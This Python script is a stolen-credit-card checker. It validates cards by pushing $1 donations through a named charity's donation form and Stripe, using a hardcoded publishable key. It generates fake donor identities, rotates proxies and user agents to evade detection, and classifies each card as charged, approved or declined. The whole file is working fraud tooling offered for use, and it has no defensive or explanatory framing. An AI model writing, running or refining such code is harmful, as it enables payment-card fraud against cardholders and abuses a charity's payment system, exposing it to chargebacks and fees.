import requests
import re
import time
import random
from user_agent import generate_user_agent
from html import unescape

PK = "pk_live_tL7CLPLhwWj0ufyKvozklYDB"

def _gdata():
    fnames = ["john","james","robert","michael","william","david","richard","joseph","thomas","charles"]
    lnames = ["smith","johnson","williams","brown","jones","garcia","miller","davis","rodriguez","martinez"]
    domains = ["gmail.com","yahoo.com","outlook.com","hotmail.com","icloud.com"]
    f = random.choice(fnames); l = random.choice(lnames)
    num = random.randint(10, 999)
    email = f"{f}.{l}{num}@{random.choice(domains)}"
    name = f"{f.capitalize()} {l.capitalize()}"
    return email, name

def _classify(resp_text):
    low = resp_text.lower()
    charged = "False"; approved = "False"; resp = resp_text[:200]
    if "donation has been processed" in low or "thank you" in low or "success" in low:
        charged = "True"; resp = "Your card was charged."
    elif "3d_secure" in low or "requires_action" in low or "authentication_required" in low:
        approved = "True"; resp = "requires_action"
    elif "incorrect_cvc" in low:
        approved = "True"; resp = "incorrect_cvc"
    elif "insufficient_funds" in low:
        approved = "True"; resp = "insufficient_funds"
    elif "card_declined" in low or "declined" in low or "card was declined" in low:
        resp = "Your card was declined."
        for kw in ["generic_decline","do_not_honor","transaction_not_allowed","fraudulent","lost_card","stolen_card"]:
            if kw in low:
                resp = kw.replace("_"," ").title(); break
    elif "invalid" in low and "number" in low:
        resp = "Invalid Card Number"
    elif "invalid" in low and "expir" in low:
        resp = "Invalid Expiry"
    elif "error" in low:
        clean = re.sub(r'<[^>]+>', '', resp_text)
        clean = unescape(clean).strip()
        if len(clean) > 5:
            resp = clean[:120]
        else:
            resp = "Error"
    return charged, approved, resp

def check_card(cc_line, proxy=None, retries=4):
    try:
        cc, mm, yy, cvv = [x.strip() for x in cc_line.split("|")[:4]]
    except Exception:
        return {"Response": "Bad card format", "Gate": "PayPal/Stripe $1", "Price": "1.00",
                "Charged": "False", "Approved": "False"}
    if len(yy) == 4: yy = yy[-2:]

    proxies = None
    if proxy:
        p = proxy
        if '@' not in p:
            parts = p.split(':')
            if len(parts) == 4:
                p = f"{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
        if not p.startswith(('http','socks')):
            proxies = {"http": f"http://{p}", "https": f"http://{p}"}
        else:
            proxies = {"http": p, "https": p}

    email, name = _gdata()
    ua = generate_user_agent()
    last_err = "ERROR"

    for _ in range(retries):
        try:
            s = requests.Session()
            params_page = {'form-id': '101', 'payment-mode': 'stripe', 'level-id': 'custom', 'custom-amount': '1'}
            r1 = s.get('https://www.unitedwaykitsap.org/Donate/', params=params_page,
                       headers={'User-Agent': ua}, proxies=proxies, timeout=45)
            html_text = r1.text
            py_match = re.search(r'name="give-form-hash" value="([^"]+)"', html_text)
            if not py_match:
                last_err = "No form hash"; continue
            form_hash = py_match.group(1)

            h_ajax = {
                'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'Origin': 'https://www.unitedwaykitsap.org',
                'Referer': 'https://www.unitedwaykitsap.org/Donate/',
                'User-Agent': ua,
                'X-Requested-With': 'XMLHttpRequest',
            }
            init_data = {
                'give-honeypot': '',
                'give-form-id-prefix': '101-1',
                'give-form-id': '101',
                'give-form-title': 'Make a gift today',
                'give-current-url': 'https://www.unitedwaykitsap.org/Donate/',
                'give-form-url': 'https://www.unitedwaykitsap.org/Donate/',
                'give-form-minimum': '1',
                'give-form-maximum': '1000000',
                'give-form-hash': form_hash,
                'give-price-id': 'custom',
                'give-recurring-logged-in-only': '',
                'give-logged-in-only': '1',
                '_give_is_donation_recurring': '0',
                'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
                'give-amount': '1',
                'give-recurring-period-donors-choice': 'month',
                'address': 'New york 50 park',
                'give_stripe_payment_method': '',
                'payment-mode': 'stripe',
                'give_title': 'Mr.',
                'give_first': name,
                'give_last': name,
                'give_company_name': name,
                'give_email': email,
                'card_name': name,
                'give_action': 'purchase',
                'give-gateway': 'stripe',
                'action': 'give_process_donation',
                'give_ajax': 'true',
            }
            s.post('https://www.unitedwaykitsap.org/wp-admin/admin-ajax.php',
                   cookies=s.cookies, headers=h_ajax, data=init_data, proxies=proxies, timeout=45)

            h_stripe = {
                'Accept': 'application/json',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Origin': 'https://js.stripe.com',
                'Referer': 'https://js.stripe.com/',
                'User-Agent': ua,
            }
            pm_data = (
                f"type=card&billing_details[name]={name}+{name}&billing_details[email]={email}"
                f"&card[number]={cc}&card[cvc]={cvv}&card[exp_month]={mm}&card[exp_year]={yy}"
                f"&payment_user_agent=stripe.js%2F1e42d46cc8%3B+stripe-js-v3%2F1e42d46cc8%3B+split-card-element"
                f"&key={PK}"
            )
            r3 = s.post('https://api.stripe.com/v1/payment_methods',
                        headers=h_stripe, data=pm_data, proxies=proxies, timeout=45)
            pm_json = r3.json()
            pm_id = pm_json.get('id')
            if not pm_id:
                err_msg = pm_json.get('error', {}).get('message', 'No PM ID')
                charged, approved, resp = _classify(err_msg)
                return {"Response": resp, "Gate": "PayPal/Stripe $1",
                        "Price": "1.00", "Charged": charged, "Approved": approved}

            h_submit = {
                'Content-Type': 'application/x-www-form-urlencoded',
                'Origin': 'https://www.unitedwaykitsap.org',
                'Referer': 'https://www.unitedwaykitsap.org/Donate/',
                'User-Agent': ua,
            }
            submit_data = {
                'give-honeypot': '',
                'give-form-id-prefix': '101-1',
                'give-form-id': '101',
                'give-form-title': 'Make a gift today',
                'give-current-url': 'https://www.unitedwaykitsap.org/Donate/',
                'give-form-url': 'https://www.unitedwaykitsap.org/Donate/',
                'give-form-minimum': '1',
                'give-form-maximum': '1000000',
                'give-form-hash': form_hash,
                'give-price-id': 'custom',
                'give-recurring-logged-in-only': '',
                'give-logged-in-only': '1',
                '_give_is_donation_recurring': '0',
                'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
                'give-amount': '1',
                'give-recurring-period-donors-choice': 'month',
                'address': 'New york 50 park',
                'give_stripe_payment_method': pm_id,
                'payment-mode': 'stripe',
                'give_title': 'Mr.',
                'give_first': name,
                'give_last': name,
                'give_company_name': name,
                'give_email': email,
                'card_name': name,
                'give_action': 'purchase',
                'give-gateway': 'stripe',
            }
            r4 = s.post('https://www.unitedwaykitsap.org/Donate/',
                        params={'payment-mode': 'stripe', 'form-id': '101'},
                        cookies=s.cookies, headers=h_submit, data=submit_data,
                        proxies=proxies, timeout=45)
            body = r4.text

            notice = re.search(r'<div[^>]*class="[^"]*give_notices[^"]*"[^>]*>(.*?)</div>\s*</div>', body, re.DOTALL)
            if notice:
                clean = re.sub(r'<[^>]+>', '', notice.group(0))
                clean = unescape(clean).strip()
            else:
                err_m = re.search(r'Error:\s*([^<]+)', body)
                clean = err_m.group(1).strip() if err_m else body[:200]

            charged, approved, resp = _classify(clean)
            return {"Response": resp, "Gate": "PayPal/Stripe $1",
                    "Price": "1.00", "Charged": charged, "Approved": approved}
        except Exception as ex:
            last_err = str(ex)[:80]
            time.sleep(1)
    return {"Response": last_err, "Gate": "PayPal/Stripe $1", "Price": "1.00",
            "Charged": "False", "Approved": "False"}
